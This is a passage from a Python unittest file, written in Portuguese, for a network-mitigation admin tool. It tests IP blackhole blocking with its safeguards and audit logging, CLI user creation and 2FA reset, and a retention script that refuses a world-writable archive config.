        self.assertEqual(self.db.audits[-1][1], "mitigacao_config")
        # bloqueio manual: travas
        self.post("/mitigacao", action="bloquear", ip="8.8.8.8", duration="30")
        self.post("/mitigacao", action="bloquear", ip="45.238.170.70", duration="30")     # pool
        self.post("/mitigacao", action="bloquear", ip="187.87.201.50", duration="30")    # protegido
        self.assertEqual(self.db.mits or [], [])
        self.post("/mitigacao", action="bloquear", ip="187.87.201.40", duration="30", reason="chamado 1")
        self.assertEqual((self.db.mits[0]["status"], self.db.mits[0]["prefix"]), ("approved", "187.87.201.40/32"))
        self.post("/mitigacao", action="testar", ip="187.87.201.60", duration="5")
        self.assertEqual(self.db.mits[1]["origin"], "test")
        self.db.mits[0]["status"] = "active"
        self.post("/mitigacao", action="retirar", id="1")
        self.assertEqual(self.db.mits[0]["status"], "withdrawing")
        self.db.mits.append(dict(self.db.mits[0], id=3, status="proposed", ip="187.87.201.41", prefix="187.87.201.41/32"))
        self.post("/mitigacao", action="aprovar", id="3")
        self.assertEqual(self.db.mits[2]["status"], "approved")
        self.assertEqual(self.db.audits[-1][1], "mitigacao_aprovar")
        page = self.c.get("/mitigacao")
        self.assertIn(b"187.87.201.41/32", page.data)
        self.assertIn(b"Establ", page.data)


class CliTests(unittest.TestCase):
    def test_create_user(self):
        from fmn_filters.admin import cli
        db = FakeStore()
        with mock.patch.object(cli.getpass, "getpass", return_value="uma-senha-boa-1"):
            self.assertEqual(cli.main(["create-user", "Admin"], store=db), 0)
        user = db.user(username="admin")
        self.assertTrue(security.verify_password("uma-senha-boa-1", user["pw_hash"]))
        self.assertEqual(cli.main(["create-user", "admin"], store=db), 1)
        self.assertEqual(cli.main(["reset-2fa", "admin"], store=db), 0)

    def test_create_user_random_password(self):
        import contextlib
        import io
        from fmn_filters.admin import cli
        db = FakeStore()
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            self.assertEqual(cli.main(["create-user", "noc", "--senha-aleatoria"], store=db), 0)
        plain = out.getvalue().split("senha inicial de noc: ")[1].split()[0]
        user = db.user(username="noc")
        self.assertGreaterEqual(len(plain), 16)
        self.assertTrue(security.verify_password(plain, user["pw_hash"]))
        self.assertTrue(user["must_change_password"])


@unittest.skipUnless(os.geteuid() == 0, "precisa de root para testar dono do arquivo")
class RetentionScriptTests(unittest.TestCase):
    def test_archive_conf_must_be_root_only(self):
        with tempfile.TemporaryDirectory() as d:
            d = Path(d)
            for sub in ("nat", "spool", "flow"):
                (d / sub).mkdir()
            old = d / "nat" / "nat-events-2026010101.tsv.gz"
            old.write_text("x")
            past = time.time() - 20 * 86400
            os.utime(old, (past, past))
            (d / "r.env").write_text("ORBYMON_LOG_RETENTION_DAYS='7'\n")
            conf = d / "a.conf"
            conf.write_text("ORBYMON_ARCHIVE_CMD=echo ARQ {}\n")
            env = dict(os.environ, ORBYMON_RETENTION_ENV=str(d / "r.env"), ORBYMON_ARCHIVE_CONF=str(conf),
                       ORBYMON_NAT_DIR=str(d / "nat"), ORBYMON_SPOOL_DIR=str(d / "spool"),
                       ORBYMON_FLOW_DIR=str(d / "flow"))
            os.chmod(conf, 0o666)
            out = subprocess.run(["bash", str(ROOT / "scripts" / "orbymon-retention.sh")], env=env,
                                 capture_output=True, text=True)
            self.assertIn("IGNORADO", out.stderr)
            self.assertNotIn("ARQ", out.stdout)
            self.assertFalse(old.exists())          # apagou sem arquivar


if __name__ == "__main__":
    unittest.main()
